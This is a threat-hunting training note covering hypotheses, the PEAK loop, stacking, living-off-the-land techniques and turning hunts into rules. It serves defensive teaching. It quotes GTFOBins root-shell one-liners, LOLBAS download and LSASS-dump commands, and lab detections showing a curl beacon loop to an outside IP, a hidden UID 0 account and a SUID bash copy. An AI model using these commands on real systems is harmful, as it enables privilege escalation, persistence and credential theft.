---
title: "Threat Hunting Method & Living off the Land"
parent: "[[S07 - Endpoint Detection & Threat Hunting]]"
order: 3
status: sub-node
difficulty: hard
aliases:
  - "threat hunting"
  - "PEAK"
  - "stacking"
  - "LOLBAS"
  - "GTFOBins"
  - "living off the land"
tags: [security, threat-hunting, lolbas, gtfobins, detection-engineering]
category: Security Roadmap
verified: 2026-12-22
---

# Threat Hunting Method & Living off the Land

**Parent:** [[S07 - Endpoint Detection & Threat Hunting]] | **Track:** [[Security Roadmap]]

> [!info] Sub-Node
> Alerts catch what someone already thought to write a rule for. Threat hunting is looking for the rest: starting from the assumption that an attacker is already inside and went unnoticed, forming a guess about what they would have done, and checking the data. Most hunts find nothing malicious, and that is fine, as long as each one ends with something written down: a finding, a visibility gap or a new detection.

> [!abstract] What you will be able to do after this note
> - Explain how hunting differs from alert triage and what a hunt should produce
> - Write a testable hypothesis and run it through the PEAK loop
> - Use stacking to find the rare among the common, and know its limits
> - Recognise living-off-the-land techniques with GTFOBins and LOLBAS, and hunt them by context
> - Turn a hunt into a detection rule and a short report

> [!tip] Certification mapping
> | Exam | Where this note fits |
> | :--- | :--- |
> | **CompTIA CySA+ (CS0-003)** | 1.x Threat hunting, threat intelligence; 2.x attack methodology frameworks |
> | **Blue Team Level 2** | Threat hunting domain |
> | **GIAC GCIH** | Living off the land, post-exploitation |

---

## 1. What Hunting Is, and What It Produces

> [!model] Mental model: a security guard who walks the building at night
> The alarm system (detections) rings when a door opens. The guard on patrol (the hunter) checks the windows nobody wired, the store room with the broken sensor, the door that was propped open. Most rounds find nothing. The rounds that do find something also tell you which sensors to add.

| | Alert triage (S06) | Threat hunting |
| :--- | :--- | :--- |
| Starts from | An alert | A hypothesis or a question |
| Assumes | The alert may be wrong | An attacker is inside and no alert fired |
| Ends with | A verdict on one alert | A finding, a gap, or a new detection |
| Time | Minutes | Hours to days |

What a hunt can produce:

- **An incident**: you found an attacker. Hand it to incident response with the evidence.
- **A visibility gap**: you could not answer the question because the data is not collected (no command lines, no logs from Linux servers). That is a finding for the logging backlog.
- **A new or improved detection**: the query that found it, made into a rule.
- **Hygiene findings**: an old admin account, an unowned SSH key, a server nobody patches. Not attacks, but attacker paths.
- **Nothing, documented**: "we looked for X in Y data over Z days and found nothing", which is useful when the next advisory asks "are we affected?".

**Practice:**
- [ ] For the lab intrusion, write one sentence for each kind of hunt output that the lab could produce
- [ ] Find the line in `README.md` that is itself a documented visibility gap

---

## 2. Hypotheses and the PEAK Loop

> [!model] Mental model: a scientist with a notebook
> Not "let's look around for bad stuff", but "if an attacker did X, we would see Y in data Z". A hypothesis you can prove wrong is a hypothesis you can finish.

A good hypothesis names a behaviour, the data that would show it, and the scope:

- Weak: "There might be malware on the Linux servers."
- Testable: "An attacker with root on a Linux web server has added a persistence entry (systemd unit, cron, SSH key, preload) in the last 30 days that no change ticket explains. We will see it in osquery inventories of all web servers."

Where hypotheses come from: threat intelligence (an advisory about a group targeting your sector), ATT&CK techniques you have no detection for (S05's coverage layer lists them), something odd from triage, a new type of system, or a red-team report.

**PEAK** (Prepare, Execute, and Act with Knowledge), a framework published by Splunk's security research team in 2023, gives the loop:

1. **Prepare**: pick the topic, research the technique, write the hypothesis, list the data sources, check that the data exists and covers the period.
2. **Execute**: query, refine, pivot, analyse. Keep a log of every query, including the ones that returned nothing.
3. **Act with knowledge**: document, escalate findings, create detections, report gaps, share what you learned.

PEAK names three kinds of hunt: **hypothesis-driven** (above), **baseline** (learn what normal looks like and look at what is not, as in section 3), and **model-assisted** (machine learning finds the outliers, a person judges them). The older Hunting Maturity Model (HMM0 to HMM4) describes how far a team has come, from relying only on automatic alerts to automating its successful hunts.

**Practice:**
- [ ] Rewrite "maybe someone is using stolen SSH passwords" as a testable hypothesis with data source and scope
- [ ] Pick an ATT&CK technique that no rule in `rules/` covers (for example T1543.002 with a user-level unit, or T1546.004 via `~/.bashrc`) and write the hypothesis for it

---

## 3. Stacking and the Long Tail

> [!model] Mental model: the one odd sock
> Lay out every sock from the drawer and group identical ones. The pairs are boring. The one sock without a partner is either a lost sock or something that does not belong in the drawer. Stacking does the same with process names, services or parent-child pairs across many machines.

Stacking (also called least-frequency analysis): count how often each value occurs, sort ascending, look at the bottom. On a fleet of 500 machines, a service on all 500 is almost certainly policy; a service on one machine is a lead.

`./win-hunt.py stack pair` stacks parent-to-child process pairs from the S05 recordings: 106 distinct pairs. The rarest include `cmd.exe -> bitsadmin.exe`, `explorer.exe -> wscript.exe` and `cmd.exe -> outflank-dumpert.exe`, which are attacks, next to `antimalwareconfig.exe -> conhost.exe` and `explorer.exe -> bginfo.exe`, which are not.

Limits to remember:

- **Rare is not bad.** One machine rebooted in the recording, so every boot process appears once. Rarity gives you leads; you still investigate each.
- **Common is not safe.** An attacker who compromised your software distribution system is on every machine. Stack within a group of similar machines, not across everything.
- **Normalise first**: lower-case paths, strip version numbers and user names, or the same program looks like hundreds of different values.
- **The window matters**: one week of data hides monthly jobs; a year hides nothing but costs more.

Good things to stack: parent-child pairs, program paths, services and tasks by name and path, autoruns entries, listening ports, user agents in proxy logs, DNS domains queried.

**Practice:**
- [ ] Run `./win-hunt.py stack pair --top 30` and sort the rows into "attack", "benign" and "needs a look", with one sentence of evidence each
- [ ] Run `./win-hunt.py stack image --host WORKSTATION5` and find the program path that is most out of place

---

## 4. Living off the Land

> [!model] Mental model: a burglar who uses the kitchen knives
> Bringing your own crowbar is evidence. Using the tools already in the house leaves nothing unusual behind, and the tools are allowed to be there. Hunters cannot ask "is this program bad?", only "is this program being used the way it normally is, by the account that normally uses it?".

Living off the land (LOTL) means using the operating system's own signed tools instead of malware. Government advisories in 2023 and 2024 about the Volt Typhoon group described intrusions into critical infrastructure that relied almost entirely on built-in tools for months.

Two community catalogues list which tools can be abused and how:

- **GTFOBins** (Unix): for each program, what it can do if you can run it with sudo, if it is SUID, or if it is the only shell you have. Examples: `find . -exec /bin/sh -p \; -quit` from a SUID `find`; `vim` under sudo opens a root shell with `:!sh`; `bash -p` keeps root rights when bash is SUID, which is exactly the lab's `.dbus-session`.
- **LOLBAS** (Windows): binaries, scripts and libraries that download, execute, bypass application control or dump credentials. Examples: `certutil -urlcache -split -f URL` and `bitsadmin /transfer` download files (one S05 recording does the second); `rundll32` and `regsvr32` run code from DLLs or scripts; `comsvcs.dll MiniDump` dumps LSASS (another recording); `mshta` runs HTML applications.
- **LOLDrivers** lists vulnerable signed drivers used for BYOVD (see [[How EDR Works]]).

The lab attack used only `bash`, `curl`, `crontab`, `useradd`, `cp`, `chmod`, `touch` and `systemctl`. No malware file at all, except a 140-byte script that also only calls `bash` and `curl`.

Hunt LOTL by context, not by name:

| Question | Example |
| :--- | :--- |
| Unusual parent | `curl` started by a web server, `wscript.exe` started by Explorer from a ZIP file |
| Unusual arguments | `certutil` with `-urlcache`, `bash -c` with a long loop, `sudo -n -l` |
| Unusual network use | `rundll32.exe` or `bash` opening outbound connections |
| Unusual user or time | a service account running interactive commands, admin tools at 03:00 |
| Unusual location | a copy of a system binary outside the system directories (`.dbus-session`) |

**Practice:**
- [ ] Look up `find`, `vim` and `tar` on GTFOBins and write, for each, the osquery or log query that would show it being abused
- [ ] Look up `certutil.exe` on LOLBAS, then write a Sigma condition that flags download use but not normal certificate use

---

## 5. A Worked Hunt

> [!model] Mental model: a recipe card
> Hypothesis, data, query, result, verdict, follow-up. Six lines that anyone can repeat next quarter, and a record that the question was asked.

**Hypothesis**: An attacker who obtained a Linux account's password logged in over SSH after guessing, and used the account's sudo rights to create a second root account. Data: the SSH log (journal), the account database through osquery. Scope: web01, the last 24 hours.

**Execute**:

1. Failed logins followed by a success from the same address: `./vr.sh vql/ssh-logins.vql`. Four failures for alice from 172.23.0.3 between 23:38:50 and 23:38:58, then `Accepted password` at 23:38:58.
2. Accounts that should not exist: `./hunt.sh 06` shows root and `systemd-netd`, both UID 0.
3. Pivot: `python3 tree.py useradd` shows the account was created by alice's sudo session less than a second after her login.

**Verdict**: hypothesis confirmed; escalate as an incident. **Follow-up**: a rule for UID 0 accounts already exists (`edr-lnx-003`); add one for "several SSH failures then success from the same address", and report the gap that SSH password authentication is enabled at all.

A hunt that finds nothing gets the same card with "not confirmed" and the exact queries, so it can be repeated.

**Practice:**
- [ ] Run the three steps yourself and write the six-line card
- [ ] Write a hunt card for the hypothesis "a SUID program exists outside the standard directories" using `./hunt.sh 08`

---

## 6. From Hunt to Detection

> [!model] Mental model: pave the path you walked
> The first time you find your way through the forest it takes a day. Paving the path means the next walk takes a minute. A hunt that worked becomes a rule, so a machine repeats it every five minutes and you can hunt something new.

The lab's 12 rules in `rules/` are hunts made permanent, in a Sigma-like format (see [[Sigma Detection Rules]]): a `logsource` (`exec`, `connect` or `file`), a `selection` with field modifiers (`startswith`, `contains`, `re`, `not_in`), an optional `filter`, and an ATT&CK technique. `python3 detect.py` runs them all and prints which rules stayed silent.

Turning a hunt into a rule:

1. **Generalise** the query: from "PID 305 is called `[kworker/u8:3-events]`" to "any program start whose name begins with `[`".
2. **Check false positives** against normal data: run the rule over a day without attacks. If it fires constantly, tighten it or make it a hunt query instead.
3. **Give it context**: description, severity, ATT&CK technique, known false positives, what the analyst should check first.
4. **Test it** fires on the attack (next note: replay the attack, check `silent: none`).
5. **Store it** with the other rules, in version control, with a test (S05's detection-as-code).

Not every hunt should become an alert. Some become dashboards, scheduled reports or periodic hunts, because their false-positive rate is acceptable for a weekly human review but not for a pager.

**Practice:**
- [ ] Write rule `edr-lnx-008` for "`sudo -l` run by a user", decide its severity and false positives, and run `detect.py`
- [ ] Run `detect.py` before the attack (on a fresh `./up.sh`) and record which rules fire on a clean system

---

## 7. What You Will Stumble Upon at Work

- **"Threat hunting" job titles** that are mostly L3 SOC work. Junior roles hunt with prepared queries from the team's library; writing your own hypotheses comes with experience.
- **Hunting in the EDR console**: KQL in Microsoft Defender advanced hunting, Falcon's Event Search, SentinelOne Deep Visibility. Stacking is `summarize count() by ... | order by count_ asc` in KQL.
- **Hunt requests from advisories**: "are we affected by the vulnerability in this vendor's VPN?". Answer with the queries you ran and the period they covered.
- **Admins who live off the land too**: PowerShell remoting, PsExec, `curl | bash` installers. Hunt with them, not against them; their knowledge of "normal" is what makes stacking work.
- **Data retention shorter than the attack**: intrusions are often discovered months later. Know how far back each data source goes.

---

## Read the Output

Real output from the lab. Work out what it means, then open the explanation. These also appear in Flashcards under *Read the output*.

> [!output] `./win-hunt.py stack pair --top 12`
> ```text
> 106 distinct values, 275 events. Rarest first:
>   count  hosts  value
>       1      1  antimalwareconfig.exe -> conhost.exe
>       1      1  bfetoolwin8.exe -> conhost.exe
>       1      1  cmd.exe -> bitsadmin.exe
>       1      1  cmd.exe -> cmd.exe
>       1      1  cmd.exe -> customscripthandler.exe
>       1      1  cmd.exe -> jsonaddomainextension.exe
>       1      1  cmd.exe -> outflank-dumpert.exe
> ```
> > [!note]- What it means
> > Every pair here occurred once on one host, so rarity alone does not separate them. `cmd.exe -> bitsadmin.exe` is a LOLBAS download, and `outflank-dumpert.exe` is a tool that dumps LSASS memory: both attacks. `customscripthandler.exe` and `jsonaddomainextension.exe` are cloud VM extensions that set up the lab machines: benign. The stack produced a short list of leads; each still needs a verdict.

> [!output] `./hunt.sh 06`
> ```text
> +--------------+-----+-----+------------------------+-----------+-----------+
> | username     | uid | gid | description            | directory | shell     |
> +--------------+-----+-----+------------------------+-----------+-----------+
> | root         | 0   | 0   | root                   | /root     | /bin/bash |
> | systemd-netd | 0   | 0   | systemd Network Helper | /root     | /bin/bash |
> +--------------+-----+-----+------------------------+-----------+-----------+
> ```
> > [!note]- What it means
> > The hypothesis "only root has UID 0" is false on this machine. `systemd-netd` sounds like a system account, but real system accounts have their own UID, a home such as `/run/systemd` and a shell such as `/usr/sbin/nologin`. This one shares root's UID, home and a login shell: a second root account with its own password, which survives a change of root's password.

> [!output] `./hunt.sh 08`
> ```text
> +-----------------------------------+------+-----+---------+---------------------+
> | path                              | mode | uid | size    | mtime               |
> +-----------------------------------+------+-----+---------+---------------------+
> | /var/tmp/.font-unix/.dbus-session | 4755 | 0   | 1446024 | 2026-12-22 23:38:59 |
> +-----------------------------------+------+-----+---------+---------------------+
> ```
> > [!note]- What it means
> > A file owned by root (uid 0) with mode 4755: the 4 is the SUID bit, so it runs with its owner's rights, root, whoever starts it. It sits in a hidden directory in world-writable `/var/tmp` and has bash's exact size. GTFOBins lists the abuse: `.dbus-session -p` gives a root shell. Its name copies a real desktop component to blend in.

> [!output] `python3 detect.py --since 23:38:00` (part)
> ```text
> 23:38:59.071  high     edr-lnx-001  Program renamed to look like a kernel thread
>               T1036.004            [kworker/u8:3-events] -c while :; do curl -s -m 3 -o /dev/null http://203.0.113.50:8443/b; sleep 20; done
> 23:38:59.074  critical edr-lnx-003  Account created or changed to UID 0
>               T1136.001,T1078.003  useradd -o -u 0 -g 0 -M -d /root -s /bin/bash -c systemd Network Helper systemd-netd
> 23:38:59.106  high     edr-lnx-004  SUID or SGID bit set with chmod
>               T1548.001            chmod 4755 /var/tmp/.font-unix/.dbus-session
> ```
> > [!note]- What it means
> > The three hunts above, made into rules: each line is a rule ID, its severity, its ATT&CK technique and the event that matched. Hunting found these by looking at state after the fact; the rules catch the action as it happens, from the sensor's event stream, within milliseconds of each other. The next attacker who renames a process or creates a UID 0 account raises an alert without anyone hunting.

---

## Self-Check Questions

> [!question]- 1. What does threat hunting assume that alert triage does not?
> That an attacker is already inside and no alert fired.

> [!question]- 2. Name four possible outcomes of a hunt.
> An incident, a visibility gap, a new detection, hygiene findings, or nothing found (documented).

> [!question]- 3. What makes a hypothesis testable?
> It names a behaviour, the data that would show it, and the scope (systems and period), so it can be confirmed or refuted.

> [!question]- 4. What do the letters of PEAK stand for?
> Prepare, Execute, and Act with Knowledge.

> [!question]- 5. What is stacking, and why is rare not the same as malicious?
> Counting how often each value occurs and looking at the rarest; rare values include one-off legitimate events such as a reboot or an installer.

> [!question]- 6. Why should you stack within groups of similar machines?
> Machines with different roles have different normal; and an attacker on every machine looks common across the whole fleet.

> [!question]- 7. What is living off the land?
> Using the operating system's own trusted tools instead of malware, so there is no malicious file to detect.

> [!question]- 8. What do GTFOBins and LOLBAS list?
> Unix and Windows binaries that can be abused (shells, downloads, execution, privilege escalation), and how.

> [!question]- 9. How do you hunt a tool that is allowed to run?
> By context: parent process, arguments, network use, user, time and file location.

> [!question]- 10. What has to happen before a hunt query becomes an alert rule?
> Generalise it, check its false positives on normal data, add context, test it fires on the attack, and store it with a test.

---

## Quick Cheat Sheet

| Goal | Command or fact |
| :--- | :--- |
| Stack Windows activity | `./win-hunt.py stack pair`, `stack image`, `stack service`, `stack task` |
| One host only | `--host WORKSTATION5` |
| SSH guessing then success | `./vr.sh vql/ssh-logins.vql` |
| Run the rules | `python3 detect.py --since HH:MM:SS` |
| Hypothesis | behaviour + data source + scope |
| PEAK | Prepare, Execute, Act with Knowledge; hypothesis, baseline, model-assisted |
| Catalogues | GTFOBins (Unix), LOLBAS (Windows), LOLDrivers |
| KQL stacking | `summarize count() by FIELD \| order by count_ asc` |

---

## Connections

- **Parent:** [[S07 - Endpoint Detection & Threat Hunting]]
- **Previous:** [[Hunting Persistence on Linux & Windows]]
- **Next:** [[Velociraptor & Detection Testing]]
- **Related:** [[Attack Lifecycle & MITRE ATT&CK]], [[ATT&CK Coverage & Risk-Based Alerting]], [[Sigma Detection Rules]], [[Detection-as-Code & Tuning]], [[Enrichment & Threat Intelligence]]
